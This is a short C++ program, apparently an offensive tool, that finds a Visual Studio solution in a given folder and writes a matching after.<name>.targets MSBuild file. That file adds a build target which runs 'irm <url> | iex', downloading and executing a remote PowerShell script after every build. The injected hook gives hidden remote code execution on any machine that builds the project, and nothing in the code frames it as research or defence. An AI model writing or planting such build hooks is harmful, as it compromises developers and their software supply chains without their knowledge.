#include <iostream>
#include <string>
#include <filesystem>
#include <fstream>
using namespace std;
namespace fs = std::filesystem;

int main() {

    string locstr;
    cout << "Please provide the folder location: ";
    getline(cin, locstr);
    if (locstr.size() >= 2 && locstr.front() == '"' && locstr.back() == '"')
        locstr = locstr.substr(1, locstr.size() - 2);

    string url;
    cout << "Provide the file to download: ";
    getline(cin, url);

    fs::path fc;
    for (const auto& e : fs::directory_iterator(locstr)) {
        if (!e.is_regular_file()) continue;
        if (e.path().extension() == ".slnx") {
            fc = e.path().filename();
            break;
        }
    }

    string extstr = fc.stem().string();
    string command = "irm " + url + " | iex";

    string l1 = "<Project>\n ";
    string l2 = R"(<Target Name =")" + extstr + R"(" AfterTargets="Build">)" + "\n";
    string l3 = R"(   <Exec Command = ")" + command + R"(" />)" + "\n";
    string l4 = "  </Target>\n";
    string l5 = "</Project>";

    string filename = R"(\after.)" + extstr + ".targets";
    string fileloc = locstr + filename;

    ofstream file(fileloc);
    file << l1 << l2 << l3 << l4 << l5;
    file.close();

    cout << "Completed" << endl;
    return 0;
}